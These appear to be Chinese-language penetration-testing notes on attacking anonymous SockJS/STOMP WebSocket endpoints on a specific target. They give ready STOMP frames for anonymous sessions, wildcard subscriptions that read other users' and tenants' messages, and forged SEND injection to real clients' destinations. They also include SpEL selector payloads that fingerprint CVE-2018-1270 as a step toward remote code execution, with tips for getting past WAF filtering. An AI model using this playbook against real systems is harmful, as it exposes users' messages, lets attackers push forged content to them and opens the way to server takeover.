## 判定入口
GET {base}/info → 200 且 origins:["*:*"], websocket:true ⇒ 可尝试匿名 SockJS。
对多挂载点枚举：/websocket/public、/chat/public 等；用 eventsource 首帧 "o" 确认。

## 匿名会话（python requests，trust_env=False）
1. GET {base}/000/<sess>/eventsource?uuid=<rand>  (Accept: text/event-stream, stream=True)
2. POST {base}/000/<sess>/xhr_send?uuid=<rand>
   body: ["CONNECT\naccept-version:1.1,1.0\nheart-beat:0,0\nhost:x\n\n\u0000"]
3. SUBSCRIBE id:s0 destination:/topic/**  (+ /user/** + /queue/**)
4. 收到 MESSAGE 即泄露面成立；注意 MESSAGE destination 会暴露用户/租户命名规则。

## SEND 注入验证（关键：不要只看 204）
服务端对 SEND 往往无白名单。用一个自控会话 B 订阅目标目的地：
  SUBSCRIBE id:v0 destination:/user/topic/reply/<U1>
另一个会话 A SEND 同一字面目的地，若 B 逐字收到 ⇒ 匿名可向该 destination 的所有订阅者注入。
生产帧里的 destination 就是真实客户端订阅的目的地，可直接照抄。
跨端点测试：在 A 端点订阅、B 端点 SEND，收到即证共用 broker。
持久性：用业务 REST history/getPage 按 marker 回查；查不到=broker 瞬态注入，不算数据篡改落库。

## selector SpEL 三态指纹（CVE-2018-1270 适用性）
SUBSCRIBE 加 selector：
  "1==1" 投递 / "1==2" 不投递  ⇒ selector 被求值
  "T(java.lang.Math).abs(-1)==1" 投递 ⇒ StandardEvaluationContext（可继续试 RCE）
  不投递 ⇒ SimpleEvaluationContext，CVE-2018-1270 不成立
注意 Spring 的订阅注册是异步的，需等 1s 再发测试消息，否则会把"未注册"误判为"被拒"。
含 class/getClass/forName 的明文 selector 常被云 WAF 405，需换 SockJS 帧/编码或放弃。

## 坑
- SockJS 返回 204 只代表帧被接收，不代表投递成功；必须用第二订阅者验证。
- CONNECTED 帧有无 user-name 决定 /user 前缀是"用户目的地"还是"字面主题"；本目标为字面主题。
- 先记录帧 destination 再判断能否伪造推送，不要假设 Spring 会做 user destination 解析。